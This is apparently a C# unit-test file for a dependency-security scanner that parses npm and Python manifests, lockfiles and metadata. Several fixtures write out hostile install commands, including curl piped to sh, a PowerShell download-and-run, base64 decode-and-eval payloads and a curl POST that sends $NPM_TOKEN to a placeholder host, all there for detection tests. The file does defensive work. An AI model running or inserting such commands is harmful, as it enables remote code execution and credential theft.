using System;
using System.Linq;

namespace DevShield
{
    internal static class AnalysisTests
    {
        public static void Run()
        {
            LimitsAnalysisToDependencyFiles();
            ReportsExactDeclarationsButNotPrivateRoot();
            IdentifiesInstalledNpmPackages();
            ResolvesNestedLegacyLockfiles();
            ResolvesModernLockfilesOnlyOnce();
            CapturesUrlsLocallyWithoutRewritingTheirPaths();
            MarksBrokenManifestsAsIncomplete();
            ReportsOnlyPinnedPythonVersions();
            ReadsOnlyInstalledDistributionHeaders();
            HandlesMissingOrAmbiguousDistributionHeaders();
            DetectsPythonStartupInstructions();
            DistinguishesOrdinaryInstallScriptsFromRiskyCombinations();
            ReportsAutomaticDownloadsWithExecution();
            DetectsEncodedExecutionAndCredentialTransfers();
            DoesNotEchoScriptArgumentsOrInvalidIdentity();
            AvoidsConfusingBundledMetadataAndInstalledPackages();
            RejectsNonCanonicalNpmIds();
            SeparatesDownloadFlagsFromUploads();
            FlagsUnresolvedPipReferences();
            RejectsInvalidNpmStructures();
        }

        private static void AvoidsConfusingBundledMetadataAndInstalledPackages()
        {
            var nested = FileAnalyzer.Analyze(@"node_modules\lib\dist\package.json",
                @"{""name"":""internal"",""version"":""1.0.0""}");
            Check.Equal(0, nested.Packages.Count, "Manifesto de subpasta não é pacote instalado");
            var alias = FileAnalyzer.Analyze("package.json", @"{""dependencies"":{
                ""local-name"":""npm:@company/release@1.2.3"", ""unknown"":""npm:release@^1.0.0""}}");
            Check.Equal("npm/@company/release@1.2.3", alias.Packages.Single().Key, "Consultar pacote original do alias");
            Check.Equal(1, alias.Unresolved, "Não inferir versão de alias sem resolução");
        }

        private static void RejectsNonCanonicalNpmIds()
        {
            var result = FileAnalyzer.Analyze("package.json", @"{""dependencies"":{
                ""https://example.invalid/private?token=abc"":""1.2.3"", ""not-pinned"": ""1.2.3-01"",
                ""folder/package"":""1.2.3"", ""truncated"":""1.0"", ""bad"":""1.2.3?private=1""}}");
            Check.Equal(0, result.Packages.Count, "Dados inválidos não podem ir para o OSV");
        }

        private static void SeparatesDownloadFlagsFromUploads()
        {
            var result = FileAnalyzer.Analyze("package.json", @"{""scripts"":{
                ""install"":""curl -f -H 'Authorization: $NPM_TOKEN' https://example.invalid/file""}}");
            Check.Equal(0, result.Findings.Count, "A opção -f de curl não realiza upload");
        }

        private static void FlagsUnresolvedPipReferences()
        {
            var result = FileAnalyzer.Analyze("requirements.txt", "-r nested.in\n-e ./project\n-c limits.txt\n");
            Check.True(result.Unresolved > 0 || result.Warning.Length > 0, "Arquivos incluídos e pastas não são versões exatas");
            Check.Equal(0, result.Packages.Count, "Não seguir arquivos externos");
        }

        private static void RejectsInvalidNpmStructures()
        {
            foreach (string text in new[] { @"{""packages"":null, ""dependencies"":{}}",
                    @"{""packages"":{""node_modules/a"":1}}", @"{""dependencies"":{""a"":[]}}" })
                Check.True(FileAnalyzer.Analyze("package-lock.json", text).Warning.Length > 0,
                    "Estrutura inválida de lockfile limita a verificação");
            Check.True(FileAnalyzer.Analyze("package.json", @"{""scripts"":{""install"":[]}}").Warning.Length > 0,
                "Script de instalação ilegível limita a verificação");
        }

        private static void ReportsOnlyPinnedPythonVersions()
        {
            var result = FileAnalyzer.Analyze("requirements-dev.txt",
                "# pacote==0.0\r\nFlask_Cors [async] == 5.0.0 ; python_version > '3.9'\r\n" +
                "demo==2!1.0rc1.post2+local \\\n  --hash=sha256:12345\n" +
                "flask-cors==5.0.0 # mesmo projeto\n--extra-index-url https://example.invalid/simple\n" +
                "outro >= 1.0\nlivre\nteste==4.*\nprojeto @ https://example.invalid/pkg.whl#sha256=xyz\n" +
                "invalido==5.1a2?key=privado\n");
            Check.Equal(2, result.Packages.Count, "Versões Python fixas e sem duplicatas");
            Check.True(result.Packages.Any(p => p.Key == "PyPI/flask-cors@5.0.0"), "Nome canônico PyPI");
            Check.True(result.Packages.Any(p => p.Version == "2!1.0rc1.post2+local"), "Versão Python composta");
            Check.Equal(5, result.Unresolved, "Marca versões abertas, inválidas e referências externas");
            Check.True(result.Urls.Contains("https://example.invalid/pkg.whl#sha256=xyz"), "Fragmento da URL");
        }

        private static void ReadsOnlyInstalledDistributionHeaders()
        {
            var result = FileAnalyzer.Analyze(@"lib-1.0.dist-info\METADATA",
                "\uFEFFMetadata-Version: 2.1\nName: My__Lib\nVersion: 1.0.dev7\n" +
                "Project-URL: Website, https://example.invalid/\n\nName: outra\nVersion: 9.9\n");
            Check.Equal(1, result.Packages.Count, "METADATA contém uma distribuição");
            Check.Equal("PyPI/my-lib@1.0.dev7", result.Packages.Single().Key, "Versão instalada no ambiente");
            Check.True(result.Urls.Contains("https://example.invalid/"), "URL do METADATA");
        }

        private static void HandlesMissingOrAmbiguousDistributionHeaders()
        {
            foreach (string headers in new[] { "Name: somente", "Name: foo\nVersion: 1.*",
                    "Name: foo\nName: bar\nVersion: 1.0", "Name: foo\nVersion: 1.0\nVersion: 2.0" })
            {
                var result = FileAnalyzer.Analyze(@"a.dist-info\METADATA", headers);
                Check.True(result.Unresolved > 0 || result.Warning.Length > 0, "Metadados insuficientes");
                Check.Equal(0, result.Packages.Count, "Ignorar versão Python incerta");
            }
        }

        private static void DetectsPythonStartupInstructions()
        {
            var result = FileAnalyzer.Analyze("startup.pth", "lib\n# import x\nimport\tpkg\nimport pkg2\n");
            Check.Equal(1, result.Findings.Count, "Uma notificação de inicialização por arquivo");
            Check.Equal("Revisar", result.Findings[0].Level, "Importação pode ter finalidade legítima");
            Check.Equal(0, FileAnalyzer.Analyze("paths.pth", "folder\n# import x\nimportant\n").Findings.Count,
                "Caminhos em .pth não geram alerta");
            var entry = FileAnalyzer.Analyze(@"site-packages\new.start", "# comment\nfoo.bar:load\n");
            Check.True(entry.Findings.Any(f => f.Level == "Revisar"), "Ponto de entrada do Python 3.15");
        }

        private static void DistinguishesOrdinaryInstallScriptsFromRiskyCombinations()
        {
            Check.Equal(0, FileAnalyzer.Analyze("package.json", @"{""scripts"":{
                ""install"":""node-gyp rebuild"", ""postinstall"":""node install.js"",
                ""preinstall"":""curl https://example.invalid/fixture"",
                ""test"":""curl https://example.invalid/fixture | sh""}}").Findings.Count,
                "Scripts normais e comandos em fases diferentes não devem virar alertas");
        }

        private static void ReportsAutomaticDownloadsWithExecution()
        {
            var result = FileAnalyzer.Analyze(@"node_modules\demo\package.json", @"{
                ""name"":""demo"",""version"":""3.4.5"",
                ""scripts"":{""postinstall"":""curl https://example.invalid/run | sh""}}");
            Check.True(result.Findings.Any(f => f.Level == "Alto" && f.Package == "demo@3.4.5"
                && (f.Title + f.Detail).Contains("postinstall")), "Explicar origem do script e pacote");
            var second = FileAnalyzer.Analyze("package.json", @"{""scripts"":{
                ""preinstall"":""powershell -c Invoke-WebRequest https://example.invalid/test -OutFile x; Start-Process x""}}");
            Check.True(second.Findings.Any(f => f.Level == "Alto"), "Download com início de processo");
        }

        private static void DetectsEncodedExecutionAndCredentialTransfers()
        {
            var encoded = FileAnalyzer.Analyze("package.json", @"{""scripts"":{
                ""prepare"":""node -e \""eval(Buffer.from(data, 'base64').toString())\""""}}");
            Check.True(encoded.Findings.Any(f => f.Level == "Alto"), "Decodificação e execução");
            var upload = FileAnalyzer.Analyze("package.json", @"{""scripts"":{
                ""install"":""curl -X POST -d $NPM_TOKEN https://example.invalid/upload""}}");
            Check.True(upload.Findings.Any(f => f.Level == "Alto"), "Envio de credencial");
            var python = FileAnalyzer.Analyze("startup.pth", "import base64; exec(base64.b64decode(data))");
            Check.True(python.Findings.Any(f => f.Level == "Alto"), "Execução dinâmica em .pth");
        }

        private static void DoesNotEchoScriptArgumentsOrInvalidIdentity()
        {
            var result = FileAnalyzer.Analyze("package.json", @"{
                ""name"":""ruim?secret=privado"", ""version"":""1.0.0"",
                ""scripts"":{""install"":""curl https://example.invalid/run?secret=privado | sh""}}");
            Check.True(result.Findings.Count > 0, "Metadados ruins não podem ocultar um script");
            Check.True(result.Findings.All(f => !(f.Title + f.Detail + f.Package).Contains("privado")),
                "Alertas não revelam parâmetros da URL, argumentos nem nomes inválidos");
        }

        private static void LimitsAnalysisToDependencyFiles()
        {
            foreach (string path in new[] { @"a\PACKAGE.JSON", "package-lock.json", "requirements.txt",
                    "requirements-dev.txt", @"a\requirements\prod.txt", @"pkg.dist-info\METADATA",
                    "startup.pth", @".venv\Lib\site-packages\pkg.start", "random.js", "app.py" })
                Check.True(FileAnalyzer.Supports(path), "Monitorar " + path);
            foreach (string path in new[] { "package-lock.json.bak", ".env", ".env.json",
                    "METADATA", @"data\METADATA", "README.txt", "demo.start", "app.exe", "lib.DLL",
                    "demo.scr", "demo.cpl", "demo.sys", "demo.ocx", "demo.node", "demo.pyd",
                    "setup.msi", "patch.msp", "demo.com" })
                Check.True(!FileAnalyzer.Supports(path), "Ignorar " + path);
        }

        private static void ReportsExactDeclarationsButNotPrivateRoot()
        {
            var result = FileAnalyzer.Analyze("package.json", @"{
                ""name"": ""projeto-privado"", ""version"": ""1.0.0"",
                ""dependencies"": {""@org/direct"": ""2.5.0-beta.1"", ""range"": ""^2.0.0""},
                ""devDependencies"": {""tools"": ""1.4"", ""tester"": ""1.2.3""},
                ""optionalDependencies"": {""sample"": ""latest""},
                ""peerDependencies"": {""peer"": ""~1.4.5""}
            }");
            Check.Equal(2, result.Packages.Count, "Consultar apenas versões npm exatas de dependências");
            Check.True(result.Packages.Any(p => p.Key == "npm/@org/direct@2.5.0-beta.1"), "Escopo npm");
            Check.True(result.Packages.Any(p => p.Key == "npm/tester@1.2.3"), "Dependência de testes");
            Check.Equal(4, result.Unresolved, "Versões npm sem resolução");
        }

        private static void IdentifiesInstalledNpmPackages()
        {
            var result = FileAnalyzer.Analyze(@"D:\app\node_modules\@org\lib\package.json",
                @"{""name"":""@org/lib"",""version"":""1.2.3""}");
            Check.Equal(1, result.Packages.Count, "Versão instalada sem lockfile");
            Check.Equal("npm/@org/lib@1.2.3", result.Packages.Single().Key, "Versão instalada");
        }

        private static void ResolvesNestedLegacyLockfiles()
        {
            var result = FileAnalyzer.Analyze("package-lock.json", @"{""lockfileVersion"":1,
                ""dependencies"":{""main"":{""version"":""1.0.0"",""dependencies"":{
                    ""inner"":{""version"":""2.1.0""}, ""local"":{""version"":""file:../local""}}}}}");
            Check.Equal(2, result.Packages.Count, "Pacotes diretos e indiretos do lock v1");
            Check.True(result.Packages.Any(p => p.Name == "inner" && p.Version == "2.1.0"), "Subdependência v1");
            Check.Equal(1, result.Unresolved, "Caminho local não define versão");
        }

        private static void ResolvesModernLockfilesOnlyOnce()
        {
            foreach (int version in new[] { 2, 3 })
            {
                var result = FileAnalyzer.Analyze("package-lock.json", @"{""lockfileVersion"":" + version + @",
                    ""packages"":{
                        """":{""name"":""privado"",""version"":""1.0.0""},
                        ""node_modules/link"":{""link"":true,""resolved"":""packages/pkg""},
                        ""packages/pkg"":{""name"":""privado"",""version"":""2.0.0""},
                        ""node_modules/foo/node_modules/@org/lib"":{""version"":""3.2.1""},
                        ""node_modules/@org/lib"":{""version"":""3.2.1""},
                        ""node_modules/alias"":{""name"":""real"",""version"":""4.5.6""}
                    }, ""dependencies"":{""legacy"":{""version"":""0.0.1""}}}");
                Check.Equal(2, result.Packages.Count, "Versões únicas em packages do lock " + version);
                Check.True(result.Packages.Any(p => p.Key == "npm/@org/lib@3.2.1"), "Escopo em pasta aninhada");
                Check.True(result.Packages.Any(p => p.Key == "npm/real@4.5.6"), "Nome original do alias");
            }
        }

        private static void CapturesUrlsLocallyWithoutRewritingTheirPaths()
        {
            var result = FileAnalyzer.Analyze("package.json", @"{""scripts"":{
                ""postinstall"": ""curl 'https:\/\/example.invalid\/A%20b?a=2&b=1'""},
                ""homepage"":""https://example.invalid/A%20b?a=2&b=1""}");
            Check.Equal(1, result.Urls.Count, "Eliminar repetições após decodificar JSON");
            Check.Equal("https://example.invalid/A%20b?a=2&b=1", result.Urls.Single(), "URL original");
        }

        private static void MarksBrokenManifestsAsIncomplete()
        {
            foreach (string text in new[] { "{broken-private", "[]", "", @"{""dependencies"":42}",
                    new string('[', 200) + new string(']', 200) })
            {
                var result = FileAnalyzer.Analyze("package.json", text);
                Check.True(result.Warning.Length > 0, "Manifesto inválido ou incompleto limita a análise");
                Check.True(!result.Warning.Contains("broken-private"), "Não exibir trecho do JSON inválido");
            }
        }
    }
}
